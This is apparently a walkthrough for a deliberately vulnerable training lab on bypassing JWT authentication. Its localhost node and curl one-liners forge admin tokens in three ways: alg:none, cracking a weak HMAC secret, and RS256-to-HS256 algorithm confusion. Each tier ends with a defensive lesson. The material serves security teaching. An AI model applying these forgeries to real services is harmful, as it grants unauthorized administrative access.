# Lab 19 — JWT Authentication Bypass ("Keyhole") · Walkthrough

## 1. The idea (in plain words)
A **JWT** (JSON Web Token) is a login badge the server hands you: three base64url parts joined by dots
— `header.payload.signature`. The header says which algorithm signs it; the payload holds your claims
(like `"role":"user"`); the signature proves the server made it.

The **whole security** rests on the server checking that signature *correctly*. If it checks it wrong,
you can rewrite the payload to `"role":"admin"` and walk in. Keyhole checks it wrong in three different
classic ways.

Sign in as **`demo` / `demo123`** — you get a token with `role:user`. The flag is at
`/api/admin/flag`, which wants `role:admin`. Forge one. The SPA lets you paste a forged token to test.

## 2. Anatomy
Decode your token (the SPA shows it, or paste it into jwt.io). Header ≈ `{"alg":"HS256","typ":"JWT"}`
or `{"alg":"RS256",...}` depending on tier; payload ≈ `{"sub":"demo","role":"user","exp":…}`.

## 3. LOW — `alg:none`
Early JWT libraries honoured `"alg":"none"`, meaning "no signature — just trust it." Keyhole does too.

Build a token with header `{"alg":"none","typ":"JWT"}`, payload `{"sub":"demo","role":"admin"}`, and an
**empty** signature (nothing after the last dot):
```bash
node -e '
const b64=o=>Buffer.from(JSON.stringify(o)).toString("base64url");
const t=b64({alg:"none",typ:"JWT"})+"."+b64({sub:"demo",role:"admin"})+".";
console.log(t)'
# then:
curl -s http://localhost:3000/api/admin/flag -H "Authorization: Bearer <that token>"
```
**Lesson:** never accept `alg:none`; pin the algorithm you expect.

## 4. MEDIUM — crack the weak HMAC secret
Medium signs with **HS256** (symmetric — the same secret signs and verifies). If that secret is
guessable, you can crack it offline from any token you hold, then mint your own.

Your `demo` token *is* a valid HS256 token, so brute-force the secret against a wordlist (this is
hashcat mode 16500 / `jwt_tool`):
```bash
node -e '
const c=require("crypto"); const tok=process.argv[1];
const [h,p,s]=tok.split("."); const input=h+"."+p;
for(const w of ["secret","password","changeme","s3cr3t","keyhole","jwtsecret"])
  if(c.createHmac("sha256",w).update(input).digest("base64url")===s){console.log("secret:",w);break;}
' "<your demo token>"
```
Once you have the secret (`s3cr3t`), sign a `role:admin` token with it and use it. **Lesson:** HMAC
secrets must be long and random; a weak one is game over.

## 5. HIGH — RS256 → HS256 algorithm confusion
High uses **RS256** (asymmetric: a private key signs, the *public* key verifies) and publishes the
public key at `/api/pubkey` — normal for RS256. The bug: the verifier picks the algorithm from the
**token header**. If you send an **HS256** token, it "verifies" it by HMAC-ing with the public key.
But the public key is *public* — you have it too!

Fetch the public key and sign an HS256 `role:admin` token using that PEM **as the HMAC secret**:
```bash
PEM=$(curl -s http://localhost:3000/api/pubkey)
node -e '
const c=require("crypto"); const pem=process.argv[1];
const b64=o=>Buffer.from(JSON.stringify(o)).toString("base64url");
const input=b64({alg:"HS256",typ:"JWT"})+"."+b64({sub:"demo",role:"admin",exp:(Date.now()/1000|0)+3600});
console.log(input+"."+c.createHmac("sha256",pem).update(input).digest("base64url"))
' "$PEM"
```
The server HMAC-verifies with the same public key → your token is "valid." **Lesson:** never let the
token choose the algorithm; pin RS256 and reject HS* (and `none`).

## 6. IMPOSSIBLE — verify it properly
The secure build: **pins the algorithm to RS256**, verifies the signature with the public key,
**rejects** `none` and any HMAC algorithm, and checks `exp`. `alg:none` is refused; a weak-secret
HS256 is refused; an HS256-signed-with-the-public-key token is refused (HS isn't allowed at all). No
forgery works.

**Lesson:** decide the algorithm *server-side* and enforce it; verify with the right key; validate
standard claims (`exp`, `iss`, `aud`); use a vetted library configured with an explicit `algorithms`
allowlist; keep HMAC secrets long/random and private keys private.

## 7. Glossary
- **JWT** — `header.payload.signature`, base64url. Stateless auth badge.
- **`alg:none`** — "unsigned" — must always be rejected.
- **HS256 vs RS256** — symmetric HMAC (one shared secret) vs asymmetric RSA (private signs, public
  verifies).
- **Algorithm confusion** — tricking an RS256 verifier into treating the public key as an HMAC secret
  by sending an HS256 token.
- **JWT cracking** — brute-forcing a weak HMAC secret offline against a captured token.
